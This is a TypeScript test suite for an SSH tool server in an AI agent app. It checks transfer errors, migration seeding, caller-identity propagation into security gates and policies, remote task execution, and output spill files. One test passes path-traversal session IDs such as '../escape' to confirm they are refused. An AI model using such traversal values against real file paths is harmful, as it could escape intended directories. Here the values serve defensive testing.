    expect(textOf(await callTool(client, 'sync', syncArgs({ timeout: 0.5 })))).toBe(
      'Sync to "web" timed out after 1s.'
    )
  })

  it('SSHS-U-175: 其余非零 → `failed (exit N)`，没输出时给一句 `(no output)`', async () => {
    writeConfig('Host web\n')
    control.transfer = { stdout: '', stderr: 'scp: no such file', exitCode: 1, timedOut: false }
    const { client } = await open()

    expect(textOf(await callTool(client, 'download', xferArgs()))).toBe(
      'Download from "web" failed (exit 1): scp: no such file'
    )

    control.transfer = { stdout: '', stderr: '   ', exitCode: 23, timedOut: false }
    const r = await callTool(client, 'sync', syncArgs({ direction: 'down' }))
    expect(r.isError).toBe(true)
    expect(textOf(r)).toBe('Sync from "web" failed (exit 23): (no output)')
  })

  it('SSHS-U-176: 连接层自己起不来时，原因原样冒到调用方', async () => {
    writeConfig('Host web\n')
    control.transfer = new Error('The `scp` command was not found on this machine.')
    const { client } = await open()

    await expect(client.callTool({ name: 'upload', arguments: xferArgs() })).rejects.toThrow(
      /`scp` command was not found/
    )
  })

  it('SSHS-U-177: 传输按 socket 点亮 —— 没有 control socket 就不亮，传失败但连接还在照样亮', async () => {
    writeConfig('Host web\n')
    const { client, events } = await open()
    const on = {
      type: 'runtime_event',
      runtimeId: 'ssh:web',
      status: { label: 'web', icon: 'Terminal', color: '#38bdf8' }
    }

    // scp 会在 argv 更靠前的位置塞 `-oControlMaster=no`，而 OpenSSH 先到先得 ——
    // 于是一次独立的传输会复用已有 master，却从不新建。按「传成了」点亮的话，
    // 同一个会话里 list-hosts 会给出相反的答案
    await callTool(client, 'upload', xferArgs())
    expect(events).toEqual([])

    control.connected.push('web')
    await callTool(client, 'upload', xferArgs())
    expect(events).toEqual([on])

    // 传失败不改变连接本身：socket 还在，胶囊就该亮着
    events.length = 0
    control.transfer = { stdout: '', stderr: 'boom', exitCode: 1, timedOut: false }
    await callTool(client, 'upload', xferArgs())
    expect(events).toEqual([on])
  })
})

// ─── 装配期对账 ──────────────────────────────────────────────────────────

describe('内置能力服务器的清单', () => {
  it('SSHS-U-41: 工厂表的键与迁移种下、留到最新的内置行同名（v22 种 ssh，v27 种 browser，v28 种 database，v29 种 chrome，v47 种 web_search；v37 种的 plan 由 v42 删掉）', async () => {
    // 两边对不上 = 会话里勾了这台服务器、建连时 registry 抛「No builtin MCP server registered」。
    // 新增一台内置能力服务器 = 工厂表加一行 + 一条种子迁移，这条用例就是那对括号；撤掉一台 = 删工厂 + 一条删行迁移
    // （任务列表 plan 2026-11-14 转为内置工具 update_plan，v42 按 id 删了它的种子行）。
    // v22 把名字写死在 SQL 里，v27 / v28 / v29 / v37 用绑定参数（(id, name, createdAt, updatedAt)），
    // v47（@shuvix/app-storage）经 db.exec 写死 id 与 name —— 三种都认
    /** 种下的内置 inproc 行：id → 名字 */
    const seeded = new Map<string, string>()
    const db = {
      prepare: (sql: string) => ({
        // v27 / v28 / v29 / v37 先查「内置行在不在 / 名字有没有被占」：空库，一律没有
        get: (): undefined => undefined,
        // v42 找勾过 mcp:plan 的会话 / 项目：空库，一行也没有
        all: (): unknown[] => [],
        run: (...args: unknown[]): void => {
          if (/DELETE\s+FROM\s+mcp_servers/i.test(sql)) {
            if (typeof args[0] === 'string') seeded.delete(args[0])
            return
          }
          if (!/INSERT[\s\S]*INTO\s+mcp_servers/i.test(sql) || !/'inproc'/.test(sql)) return
          const literal = /VALUES\s*\(\s*\?\s*,\s*'([^']+)'\s*,\s*'inproc'/i.exec(sql)
          const name = literal ? literal[1] : args[1]
          if (typeof args[0] === 'string' && typeof name === 'string') seeded.set(args[0], name)
        }
      }),
      exec: (sql: string): void => {
        const m =
          /INSERT[\s\S]*INTO\s+mcp_servers[\s\S]*VALUES\s*\(\s*'([^']+)'\s*,\s*'([^']+)'\s*,\s*'inproc'/i.exec(
            sql
          )
        if (m) seeded.set(m[1], m[2])
      }
    }

    for (const version of [22, 27, 28, 29, 37, 42]) {
      const m = migrations.find((x) => x.version === version)
      expect(m, `迁移 v${version} 应当存在（内置能力服务器的种子 / 撤行）`).toBeDefined()
      m!.up(db as unknown as Parameters<(typeof migrations)[number]['up']>[0])
    }
    const v47 = APP_SCHEMA_MIGRATIONS.find((x) => x.version === 47)
    expect(v47, '迁移 v47 应当存在（web_search 种子行）').toBeDefined()
    await v47!.up(db as unknown as Parameters<(typeof APP_SCHEMA_MIGRATIONS)[number]['up']>[0])

    const live = [...seeded.values()].sort()
    expect(live).toEqual(['browser', 'chrome', 'database', 'ssh', 'web_search'])
    expect(Object.keys(BUILTIN_MCP_FACTORIES).sort()).toEqual(live)
  })
})

// ─── P2-07：调用身份（taskId / conversationId 经 `_meta` → opts 与安全主体） ─────────
//
// 一份 ssh 实例由根 agent 与它派出的 agent 共用。客户端（McpManager）只给可信 server 带
// `shuvix.dev/taskId` / `shuvix.dev/conversationId`；服务器把它们原样并进每道门的 opts（没带 / 不合法
// = 键不出现），并把 scope 的 agentOf 交给 getDesktopSecurityContext —— 主体按每次 enforce 的
// conversationId 现认。认不出一律落回今天的 root。

/** exec 一次，带上给定的 `_meta`（可无） */
const execWith = (
  client: Client,
  meta?: Record<string, unknown>,
  patch: Record<string, unknown> = {}
): Promise<ListHostsResult> => callTool(client, 'exec', execArgs(patch), meta)

describe('P2-07 ssh 的调用身份', () => {
  it('P2-07-10 exec 的 opts 恰是 SSHS-U-104 那七项再加 taskId / conversationId；客体不变', async () => {
    writeConfig('Host web\n')
    const { client } = await open({ agentOf: makeAgentOf() })

    await execWith(client, M2, { command: 'df -h', description: 'disk usage' })

    expect(gate.calls).toHaveLength(1)
    expect(gate.calls[0].object).toStrictEqual({ channel: 'ssh', command: 'df -h', host: 'web' })
    expect(gate.calls[0].opts).toStrictEqual({
      toolCallId: 'tc-2',
      taskId: 21,
      conversationId: 2,
      toolName: 'mcp__ssh__exec',
      description: 'disk usage',
      abortError: 'Aborted',
      signal: expect.any(AbortSignal),
      onOther: 'return',
      missingChannel: 'deny'
    })
    // 服务器把 scope 的 agentOf 原样交给了安全门面
    expect(gate.ctxs.at(-1)?.agentOf).toBeTypeOf('function')
  })

  it.each([
    ['派生 explore', M2, SUBJ_E(), 21, 2, 'tc-2'],
    ['权限审查员', M3, SUBJ_R(), 22, 3, 'tc-3']
  ])(
    'P2-07-11 主体与询问事件跟着调用方走（%s）；卡片照旧按 toolCallId 路由，放行后才跑',
    async (_label, meta, subject, taskId, conversationId, toolCallId) => {
      writeConfig('Host web\n')
      gate.recordEvents = true
      const agentOf = makeAgentOf()
      const { client, asks } = await open({ agentOf })

      // 出厂的 ask-on-command 对远端命令问一次
      await execWith(client, meta)

      expect(gate.events).toHaveLength(1)
      expect(gate.events[0]).toMatchObject({ toolCallId, taskId, conversationId })
      expect(subjectOf(gate.events[0])).toStrictEqual(subject)
      expect(agentOf).toHaveBeenCalledWith(conversationId)
      expect(asks).toHaveLength(1)
      expect(asks[0]).toMatchObject({ id: toolCallId, command: 'ssh web: uptime' })
      expect(control.exec).toHaveLength(1)
    }
  )

  it('P2-07-12 按主体写的用户策略在同一份实例上逐次生效：派生 explore 被拒，根 agent 照常问', async () => {
    writeConfig('Host web\n')
    gate.recordEvents = true
    gate.policies.push(
      userPolicy('no-explore-ssh', [
        {
          effect: 'deny',
          match:
            "object.type == 'command' && subject.agentKind == 'spawned' && subject.profile == 'explore'"
        }
      ])
    )
    const { client, asks } = await open({ agentOf: makeAgentOf() })

    await expect(execWith(client, M2)).rejects.toThrow(/Denied by security policy rule/)
    expect(asks).toEqual([])
    expect(control.exec).toEqual([])

    await execWith(client, M1)
    expect(asks).toHaveLength(1)
    expect(gate.events).toHaveLength(1)
    expect(subjectOf(gate.events[0])).toStrictEqual(SUBJ_WORK())
    expect(control.exec).toHaveLength(1)
  })

  it('P2-07-13 传输：路径门与 sync 的命令门都带上调用身份；路径门仍然没有 onOther / signal', async () => {
    writeConfig('Host web\n')
    gate.recordEvents = true
    const { client } = await open({ agentOf: makeAgentOf() })

    await callTool(client, 'upload', xferArgs(), M2)
    expect(gate.pathCalls[0].opts).toStrictEqual({
      toolCallId: 'tc-2',
      taskId: 21,
      conversationId: 2,
      toolName: 'mcp__ssh__upload',
      displayPath: '/ws/report.txt',
      description: 'Send to "web": /srv/report.txt',
      abortError: 'Aborted',
      missingChannel: 'deny'
    })
    expect('onOther' in pathOptsOf(0)).toBe(false)
    expect('signal' in pathOptsOf(0)).toBe(false)

    await callTool(client, 'download', xferArgs(), M2)
    expect(pathOptsOf(1)).toMatchObject({ toolCallId: 'tc-2', taskId: 21, conversationId: 2 })

    await callTool(client, 'sync', syncArgs({ remotePath: '/srv/app' }), M3)
    expect(pathOptsOf(2)).toMatchObject({ toolCallId: 'tc-3', taskId: 22, conversationId: 3 })
    expect(gate.calls).toHaveLength(1)
    expect(optsOf(0)).toMatchObject({ toolCallId: 'tc-3', taskId: 22, conversationId: 3 })
    // 工作目录里的本地路径不问；sync 的命令门问一次 —— 每个事件的主体都是审查员
    expect(gate.events.length).toBeGreaterThan(0)
    for (const e of gate.events) expect(subjectOf(e)).toStrictEqual(SUBJ_R())
  })

  it.each([
    ['没有 `_meta`', undefined],
    ['只有 toolCallId', { 'shuvix.dev/toolCallId': 'tc-7' }]
  ])(
    'P2-07-14 %s → 回落到今天：opts 里没有两个 id 键，主体 root，不问 agentOf',
    async (_label, meta) => {
      writeConfig('Host web\n')
      gate.recordEvents = true
      const agentOf = makeAgentOf()
      const { client } = await open({ agentOf })

      await execWith(client, meta)

      const opts = optsOf()
      expect('taskId' in opts).toBe(false)
      expect('conversationId' in opts).toBe(false)
      expect(opts.toolCallId).toMatch(meta ? /^tc-7$/ : /^ssh-.+$/)
      expect(gate.events).toHaveLength(1)
      expect(subjectOf(gate.events[0])).toStrictEqual(SUBJ_ROOT0())
      expect(agentOf).not.toHaveBeenCalled()
    }
  )

  const BAD_IDS: Array<[string, unknown]> = [
    ["'21'", '21'],
    ['2.5', 2.5],
    ['NaN', NaN],
    ['null', null],
    ['true', true],
    ['{}', {}]
  ]

  it.each(BAD_IDS)('P2-07-15 taskId = %s → 当没带；conversationId 照常认人', async (_l, bad) => {
    writeConfig('Host web\n')
    gate.recordEvents = true
    const { client } = await open({ agentOf: makeAgentOf() })

    await execWith(client, metaOf('tc-9', 'sub-a1', bad, 2))

    expect('taskId' in optsOf()).toBe(false)
    expect(optsOf().conversationId).toBe(2)
    expect(subjectOf(gate.events[0])).toStrictEqual(SUBJ_E())
  })

  it.each(BAD_IDS)(
    'P2-07-15 conversationId = %s → 当没带：不问 agentOf，主体 root；taskId 照带',
    async (_l, bad) => {
      writeConfig('Host web\n')
      gate.recordEvents = true
      const agentOf = makeAgentOf()
      const { client } = await open({ agentOf })

      await execWith(client, metaOf('tc-9', 'sub-a1', 21, bad))

      expect('conversationId' in optsOf()).toBe(false)
      expect(optsOf().taskId).toBe(21)
      expect(agentOf).not.toHaveBeenCalled()
      expect(subjectOf(gate.events[0])).toStrictEqual(SUBJ_ROOT0())
    }
  )

  it('P2-07-15 只带一半：只有 taskId → 没有 conversationId、主体 root；只有 conversationId → 没有 taskId、认出调用方', async () => {
    writeConfig('Host web\n')
    gate.recordEvents = true
    const { client } = await open({ agentOf: makeAgentOf() })

    await execWith(client, { 'shuvix.dev/toolCallId': 'tc-9', 'shuvix.dev/taskId': 5 })
    expect(optsOf(0)).toMatchObject({ toolCallId: 'tc-9', taskId: 5 })
    expect('conversationId' in optsOf(0)).toBe(false)
    expect(subjectOf(gate.events[0])).toStrictEqual(SUBJ_ROOT0())

    await execWith(client, { 'shuvix.dev/conversationId': 2 })
    expect(optsOf(1).conversationId).toBe(2)
    expect('taskId' in optsOf(1)).toBe(false)
    expect(subjectOf(gate.events[1])).toStrictEqual(SUBJ_E())
  })

  it('P2-07-16a 认不出的对话（agentOf 回 undefined）→ opts 照带 999，主体 root', async () => {
    writeConfig('Host web\n')
    gate.recordEvents = true
    const { client } = await open({ agentOf: makeAgentOf() })

    await execWith(client, metaOf('tc-9', undefined, 30, 999))

    expect(optsOf().conversationId).toBe(999)
    expect(subjectOf(gate.events[0])).toStrictEqual(SUBJ_ROOT0())
  })

  it('P2-07-16b agentOf 抛错 → 这次调用不因此失败：主体 root，放行后照跑', async () => {
    writeConfig('Host web\n')
    gate.recordEvents = true
    const { client } = await open({
      agentOf: () => {
        throw new Error('gone')
      }
    })

    const r = await execWith(client, M2)

    expect(r.isError).toBeFalsy()
    expect(subjectOf(gate.events[0])).toStrictEqual(SUBJ_ROOT0())
    expect(control.exec).toHaveLength(1)
  })

  it('P2-07-17 宿主没接 agentOf → opts 照带两个 id，主体 root', async () => {
    writeConfig('Host web\n')
    gate.recordEvents = true
    const { client } = await open()

    await execWith(client, M2)

    expect(optsOf()).toMatchObject({ taskId: 21, conversationId: 2 })
    expect(subjectOf(gate.events[0])).toStrictEqual(SUBJ_ROOT0())
  })

  it('P2-07-18 不过门的工具（list-hosts / disconnect）：不碰任何门、不问 agentOf，产出与不带 `_meta` 时一字不差', async () => {
    writeConfig('Host web\nHost api\n')
    const agentOf = makeAgentOf()
    const { client } = await open({ agentOf })

    const plainHosts = await callTool(client, 'list-hosts', {})
    const metaHosts = await callTool(client, 'list-hosts', {}, M2)
    expect(metaHosts).toStrictEqual(plainHosts)

    const plainDisc = await callTool(client, 'disconnect', { host: 'web' })
    const metaDisc = await callTool(client, 'disconnect', { host: 'web' }, M2)
    expect(metaDisc).toStrictEqual(plainDisc)

    expect(gate.calls).toEqual([])
    expect(gate.pathCalls).toEqual([])
    expect(agentOf).not.toHaveBeenCalled()
  })

  it('P2-07-19 带着调用身份，卡片挂着时被取消 → 放行来晚了也不跑（SSHS-U-122 的变体）', async () => {
    writeConfig('Host web\n')
    let release!: (r: InputResponse) => void
    const { client, asks } = await open({
      agentOf: makeAgentOf(),
      respond: () => new Promise<InputResponse>((r) => (release = r))
    })

    const ac = new AbortController()
    const pending = client.callTool({ name: 'exec', arguments: execArgs(), _meta: M2 }, undefined, {
      signal: ac.signal
    })
    while (asks.length === 0) await new Promise((r) => setTimeout(r, 1))

    ac.abort(new Error('user stopped the run'))
    await expect(pending).rejects.toThrow()
    release({ kind: 'ask', allowed: true })
    await new Promise((r) => setTimeout(r, 5))

    expect(control.exec).toEqual([])
  })

  it('P2-07-19 SSHS-U-SG1（exec）带着调用身份：signal 仍按请求各自一份', async () => {
    await expectGateSignalIsPerRequest(
      'exec',
      () => execArgs(),
      () => control.exec.length,
      { cancelled: M2, kept: M1 }
    )
  })

  it('P2-07-19 SSHS-U-SG1（sync）带着调用身份：signal 仍按请求各自一份', async () => {
    await expectGateSignalIsPerRequest(
      'sync',
      () => syncArgs({ remotePath: '/srv/app' }),
      () => control.sync.length,
      { cancelled: M2, kept: M1 }
    )
  })

  it('P2-07-52 两条会话各一份实例：同一个对话号各按自己会话的 agentOf 认人，卡片只进自己的面板', async () => {
    writeConfig('Host web\n')
    gate.recordEvents = true
    const agentOf1 = vi.fn((c: number) => (c === 2 ? SPAWN_E : undefined))
    const agentOf2 = vi.fn((c: number) =>
      c === 2 ? { profileName: 'bot', kind: 'root' as const } : undefined
    )
    const s1 = await open({ sessionId: 's1', agentOf: agentOf1 })
    const s2 = await open({ sessionId: 's2', agentOf: agentOf2 })

    await execWith(s1.client, metaOf('tc-a', 'sub-a1', 21, 2))
    expect(agentOf1).toHaveBeenCalledTimes(1)
    expect(agentOf2).not.toHaveBeenCalled()

    await execWith(s2.client, metaOf('tc-b', 's2', 31, 2))
    expect(agentOf1).toHaveBeenCalledTimes(1)
    expect(agentOf2).toHaveBeenCalledTimes(1)

    expect(gate.events.map(subjectOf)).toStrictEqual([
      { kind: 'agent', sessionId: 's1', agentKind: 'spawned', profileName: 'explore' },
      { kind: 'agent', sessionId: 's2', agentKind: 'root', profileName: 'bot' }
    ])
    expect(s1.asks.map((a) => a.id)).toEqual(['tc-a'])
    expect(s2.asks.map((a) => a.id)).toEqual(['tc-b'])
  })
})

describe('ssh exec 经远端任务（runner）', () => {
  const RUNNER = {
    kind: 'runner',
    systemd: false,
    probe: { os: 'Linux', group: 'setsid', homeWritable: true, killUserProcesses: false }
  }
  beforeEach(() => {
    remote.mode = undefined
    remote.runs = []
    remote.running = 0
    remote.outcome = {
      kind: 'settled',
      output: 'ok\n',
      exitCode: 0,
      reason: 'finished',
      status: 'done'
    }
  })
  afterEach(() => {
    remote.mode = undefined
  })

  it('SSHS-R-1: runner 主机的前台命令交给 runRemoteCommand，直连那条路一次都不走', async () => {
    writeConfig('Host web\n')
    remote.mode = RUNNER
    remote.outcome = {
      kind: 'settled',
      output: 'boom\n',
      exitCode: 7,
      reason: 'finished',
      status: 'error'
    }
    const { client } = await open()
    const r = await callTool(
      client,
      'exec',
      execArgs({ command: 'make', description: 'build', timeout: 30 }),
      { 'shuvix.dev/toolCallId': 'tc-r1' }
    )
    expect(textOf(r)).toBe('boom\n\n[Exit code: 7]')
    expect(control.exec).toHaveLength(0)
    expect(remote.runs).toHaveLength(1)
    expect(remote.runs[0]).toMatchObject({
      toolCallId: 'tc-r1',
      alias: 'web',
      command: 'make',
      description: 'build',
      background: false,
      timeoutSec: 30,
      mode: RUNNER
    })
    // 前台接中止信号：停止生成 = 停掉远端那条命令
    expect(remote.runs[0].signal).toBeInstanceOf(AbortSignal)
  })

  it('SSHS-R-2: 超时说「超时」，中止交回 Aborted，起不来交回原因（isError）', async () => {
    writeConfig('Host web\n')
    remote.mode = RUNNER
    const { client } = await open()
    remote.outcome = {
      kind: 'settled',
      output: 'partial\n',
      exitCode: 143,
      reason: 'timeout',
      status: 'killed'
    }
    expect(textOf(await callTool(client, 'exec', execArgs({ timeout: 5 })))).toBe(
      'partial\n\n[Command timed out after 5s]'
    )
    remote.outcome = {
      kind: 'settled',
      output: '',
      exitCode: 143,
      reason: 'abort',
      status: 'killed'
    }
    const aborted = await callTool(client, 'exec', execArgs())
    expect(aborted.isError).toBe(true)
    expect(textOf(aborted)).toBe('Aborted')
    remote.outcome = { kind: 'failed', message: 'Authentication to "web" was refused' }
    const failed = await callTool(client, 'exec', execArgs())
    expect(failed.isError).toBe(true)
    expect(textOf(failed)).toContain('Authentication to "web" was refused')
  })

  it('SSHS-R-3: 后台 —— 询问卡片标后台、不接中止、回执给任务 id 与本机镜像路径', async () => {
    writeConfig('Host web\n')
    remote.mode = RUNNER
    remote.outcome = {
      kind: 'background',
      taskId: 'tc-bg',
      logPath: '/tr/S/tc-bg.log',
      logBytes: 12
    }
    const { client } = await open()
    const r = await callTool(
      client,
      'exec',
      execArgs({ command: 'make all', run_in_background: true }),
      {
        'shuvix.dev/toolCallId': 'tc-bg'
      }
    )
    expect(gate.calls[0].opts).toMatchObject({ background: true })
    expect(remote.runs[0]).toMatchObject({ background: true, signal: undefined })
    expect(textOf(r)).toBe(
      'Background task started on "web", task id tc-bg (12 bytes of output so far). Its output is being copied to:\n/tr/S/tc-bg.log'
    )
  })

  it('SSHS-R-4: 后台任务满了 —— 先停一个，runRemoteCommand 一次都不调', async () => {
    writeConfig('Host web\n')
    remote.mode = RUNNER
    remote.running = 8
    const { client } = await open()
    const r = await callTool(client, 'exec', execArgs({ run_in_background: true }))
    expect(r.isError).toBe(true)
    expect(textOf(r)).toContain('shuvix task stop <task id>')
    expect(remote.runs).toHaveLength(0)
  })

  it('SSHS-R-5: 只能直连的主机 —— 前台照跑并说一次为什么，后台直接拒绝', async () => {
    writeConfig('Host win\n')
    remote.mode = { kind: 'direct', reason: 'it has no POSIX shell that ShuviX can drive' }
    control.result = { stdout: 'C:\\>', stderr: '', exitCode: 0, timedOut: false }
    const { client } = await open()
    const first = await callTool(client, 'exec', execArgs({ host: 'win' }))
    expect(textOf(first)).toContain('[Note: commands on "win" run over a plain connection')
    const second = await callTool(client, 'exec', execArgs({ host: 'win' }))
    expect(textOf(second)).toBe('C:\\>')
    const bg = await callTool(client, 'exec', execArgs({ host: 'win', run_in_background: true }))
    expect(bg.isError).toBe(true)
    expect(textOf(bg)).toContain('"win" cannot run background tasks')
    expect(remote.runs).toHaveLength(0)
  })

  it('SSHS-R-6: 探测时就连不上 —— 翻译成可操作的说明，不跑命令', async () => {
    writeConfig('Host web\n')
    remote.mode = {
      kind: 'unreachable',
      result: {
        stdout: '',
        stderr: 'Host key verification failed.',
        exitCode: 255,
        timedOut: false
      }
    }
    const { client } = await open()
    const r = await callTool(client, 'exec', execArgs())
    expect(r.isError).toBe(true)
    expect(textOf(r)).toContain('known_hosts')
    expect(control.exec).toHaveLength(0)
    expect(remote.runs).toHaveLength(0)
  })
})

// ─── 托管 SSH 主机执行面原地 spill_uri 落盘（SSHS-SP-01 ~ SSHS-SP-07） ──────────

describe('ssh 托管主机执行面原地 spill_uri 落盘', () => {
  const MANAGED_RECORD: SshCredentialRecord = {
    id: 'managed-prod-1',
    name: 'managed-prod',
    host: '10.20.30.40',
    port: 2222,
    username: 'ops',
    authType: 'password',
    privateKey: '',
    passphrase: '',
    password: 'secret-password',
    jumpHostId: null,
    description: 'production managed host',
    createdAt: 1,
    updatedAt: 1
  }

  const MANAGED_SAFE: SshCredentialSafeRecord = {
    id: MANAGED_RECORD.id,
    name: MANAGED_RECORD.name,
    host: MANAGED_RECORD.host,
    port: MANAGED_RECORD.port,
    username: MANAGED_RECORD.username,
    authType: MANAGED_RECORD.authType,
    hasPrivateKey: false,
    hasPassphrase: false,
    hasPassword: true,
    jumpHostId: null,
    description: MANAGED_RECORD.description,
    createdAt: 1,
    updatedAt: 1
  }

  const managedStore: ManagedSshStorePort = {
    findAllSafe: () => [MANAGED_SAFE],
    findById: (id) => (id === MANAGED_RECORD.id ? MANAGED_RECORD : undefined)
  }

  type SshExecCallParams = Parameters<ExecSshClientPort['sshExec']>[0]
  type SshExecCallResult = Awaited<ReturnType<ExecSshClientPort['sshExec']>>

  async function openManaged(opts: {
    sessionId?: string
    onSshExec?: (params: SshExecCallParams, signal?: AbortSignal) => Promise<SshExecCallResult>
  }): Promise<{
    client: Client
    clientTransport: Transport
    execCalls: SshExecCallParams[]
  }> {
    const execCalls: SshExecCallParams[] = []
    const fakeExecClient: ExecSshClientPort = {
      sshTest: async () => ({ success: true }),
      sshExec: async (params, signal) => {
        execCalls.push(params)
        if (opts.onSshExec) return opts.onSshExec(params, signal)
        return {
          stdout: 'ok\n',
          stderr: '',
          exit_code: 0,
          timed_out: false,
          aborted: false
        }
      },
      sshUpload: async () => ({ ok: true, bytes: 0 }),
      sshDownload: async () => ({ ok: true, bytes: 0 }),
      sshDisconnect: async () => ({ was_connected: false, closed: [] })
    }

    const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair()
    await createSshMcpServerFactory({
      configPath,
      managedStore,
      execClient: () => fakeExecClient
    })(
      {
        sessionId: opts.sessionId ?? 'sess-managed-1',
        requestUserInput: async () => ({ kind: 'ask', allowed: true }),
        emitChatEvent: () => {}
      },
      serverTransport
    )
    const client = new Client({ name: 'test-managed', version: '0.0.0' })
    await client.connect(clientTransport)
    return { client, clientTransport, execCalls }
  }

  it('CM-L01: 托管 SSH exec 程序化调用下发 1 MiB 上限，spill 返回带 locator 的错误', async () => {
    writeConfig('')
    const { client, clientTransport, execCalls } = await openManaged({
      onSshExec: async () => ({
        stdout: 'partial output',
        stderr: '',
        exit_code: 0,
        timed_out: false,
        aborted: false,
        spilled: true,
        total_bytes: 1_048_577,
        total_lines: 1
      })
    })
    try {
      const result = await callTool(
        client,
        'exec',
        execArgs({ host: 'managed-prod', command: 'cat big.json' }),
        {
          'shuvix.dev/toolCallId': 'cm-large',
          'shuvix.dev/programmatic': '1'
        }
      )
      expect(execCalls[0].inline_max_bytes).toBe(1_048_576)
      expect(result.isError).toBe(true)
      expect(textOf(result)).toContain('shuvix://tool-result/cm-large.txt')
    } finally {
      await clientTransport.close()
    }
  })

  it('SSHS-SP-01: 托管 SSH exec 下发 spill_uri 与 inline_max_bytes，并清洗 toolCallId（含空串兜底）', async () => {
    writeConfig('')
    const { client, clientTransport, execCalls } = await openManaged({ sessionId: 'sess-safe-01' })

    // 1. 携带含路径字符的 toolCallId -> 清洗为安全文件名
    const r1 = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'ls -la' }),
      { 'shuvix.dev/toolCallId': 'call/a:b..c?d' }
    )
    expect(r1.isError).toBeFalsy()
    expect(execCalls).toHaveLength(1)
    expect(execCalls[0]).toMatchObject({
      session_id: 'sess-safe-01',
      alias: 'managed-prod',
      command: 'ls -la',
      spill_uri: 'shuvix://tool-result/sess-safe-01/call_a_b__c_d.txt',
      inline_max_bytes: DEFAULT_MAX_BYTES
    })

    // 2. 缺省 toolCallId（空串） -> 回退为 ssh-<timestamp>.txt
    const r2 = await callTool(client, 'exec', execArgs({ host: 'managed-prod', command: 'pwd' }))
    expect(r2.isError).toBeFalsy()
    expect(execCalls).toHaveLength(2)
    expect(execCalls[1].spill_uri).toMatch(/^shuvix:\/\/tool-result\/sess-safe-01\/ssh-\d+\.txt$/)
    expect(execCalls[1].inline_max_bytes).toBe(DEFAULT_MAX_BYTES)

    await clientTransport.close()
  })

  it.each(['', '.', '..', '../escape', 'a/b', 'a\\b'])(
    'SSHS-SP-02: 不安全 sessionId (%j) 不下发 spill_uri 与 inline_max_bytes',
    async (badSessionId) => {
      writeConfig('')
      const { client, clientTransport, execCalls } = await openManaged({
        sessionId: badSessionId,
        onSshExec: async () => ({
          stdout: 'still runs inline\n',
          stderr: '',
          exit_code: 0,
          timed_out: false,
          aborted: false,
          // 即使底层误报 spilled: true，没有 spillUri 也不应输出逻辑 URI banner
          spilled: true,
          total_bytes: 99999,
          total_lines: 500
        })
      })

      const r = await callTool(
        client,
        'exec',
        execArgs({ host: 'managed-prod', command: 'echo hi' }),
        { 'shuvix.dev/toolCallId': 'tc-unsafe' }
      )
      expect(r.isError).toBeFalsy()
      expect(execCalls).toHaveLength(1)
      expect(execCalls[0]).not.toHaveProperty('spill_uri')
      expect(execCalls[0]).not.toHaveProperty('inline_max_bytes')
      expect(textOf(r)).toBe('still runs inline')
      expect(textOf(r)).not.toContain('Full output saved to:')

      await clientTransport.close()
    }
  )

  it('SSHS-SP-03: spilled=true 返回逻辑 URI（不泄露 sessionId / 物理路径）并保留退出码与超时标注', async () => {
    writeConfig('')
    let mode: 'ok' | 'exit' | 'timeout' = 'ok'
    const { client, clientTransport } = await openManaged({
      sessionId: 'secret-session-uuid-999',
      onSshExec: async () => ({
        stdout:
          'FIRST-LINE\n\n... [omitted 110.0KB from middle of 120.6KB total output] ...\n\nLAST-LINE',
        stderr: '',
        exit_code: mode === 'exit' ? 7 : mode === 'timeout' ? 124 : 0,
        timed_out: mode === 'timeout',
        aborted: false,
        spilled: true,
        total_bytes: 123_456,
        total_lines: 4_200
      })
    })

    // 1. 正常退出码 0
    mode = 'ok'
    const rOk = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'cat big.log' }),
      { 'shuvix.dev/toolCallId': 'tc-big-1' }
    )
    expect(rOk.isError).toBeFalsy()
    const tOk = textOf(rOk)
    expect(tOk).toContain(`[Output truncated: 4200 lines / ${formatSize(123_456)}]`)
    expect(tOk).toContain('[Full output saved to: shuvix://tool-result/tc-big-1.txt]')
    expect(tOk).toContain('[IMPORTANT: Use the Read or Grep tool to inspect the full output]')
    expect(tOk).toContain('FIRST-LINE')
    expect(tOk).toContain('LAST-LINE')
    expect(tOk).not.toContain('secret-session-uuid-999')
    expect(tOk).not.toMatch(/\/tool_results\//)
    expect(tOk).not.toContain('[Exit code:')
    expect(tOk).not.toContain('[Command timed out')

    // 2. 非零退出码
    mode = 'exit'
    const rExit = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'make' }),
      { 'shuvix.dev/toolCallId': 'tc-big-2' }
    )
    expect(textOf(rExit)).toContain('[Full output saved to: shuvix://tool-result/tc-big-2.txt]')
    expect(textOf(rExit)).toContain('\n\n[Exit code: 7]')

    // 3. 超时（优先于非零退出码标注）
    mode = 'timeout'
    const rTimeout = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'tail -f app.log', timeout: 15 }),
      { 'shuvix.dev/toolCallId': 'tc-big-3' }
    )
    expect(textOf(rTimeout)).toContain('[Full output saved to: shuvix://tool-result/tc-big-3.txt]')
    expect(textOf(rTimeout)).toContain('\n\n[Command timed out after 15s]')
    expect(textOf(rTimeout)).not.toContain('[Exit code:')

    await clientTransport.close()
  })

  it('SSHS-SP-04: 接入真实 processToolOutput，常规大输出与 30,000 行极短行预览均零回弹不覆写原文件', async () => {
    writeConfig('')
    // 1. 常规 ~8.5 KiB 预览
    const regularPreview =
      `${Array.from({ length: 80 }, (_, i) => `head line ${i}: ${'x'.repeat(40)}`).join('\n')}\n\n` +
      '... [omitted 1.2MB from middle of 1.2MB total output] ...\n\n' +
      Array.from({ length: 80 }, (_, i) => `tail line ${i}: ${'y'.repeat(40)}`).join('\n')

    // 2. D2 回归：30,000 行极短行 "a\n" 在 execd 经 80+80 行上限截断后的预览（~165 行，远低于 maxLines=2000）
    const shortLinePreview =
      `${Array.from({ length: 80 }, () => 'a').join('\n')}\n\n` +
      '... [omitted 58.3KB from middle of 58.6KB total output] ...\n\n' +
      Array.from({ length: 80 }, () => 'a').join('\n')

    const scenarios = [
      { id: 'tc-reg', preview: regularPreview, bytes: 1_250_000, lines: 18_000 },
      { id: 'tc-short-30k', preview: shortLinePreview, bytes: 60_000, lines: 30_000 }
    ]

    for (const sc of scenarios) {
      const { client, clientTransport } = await openManaged({
        sessionId: 'sess-zero-boomerang',
        onSshExec: async () => ({
          stdout: sc.preview,
          stderr: '',
          exit_code: 0,
          timed_out: false,
          aborted: false,
          spilled: true,
          total_bytes: sc.bytes,
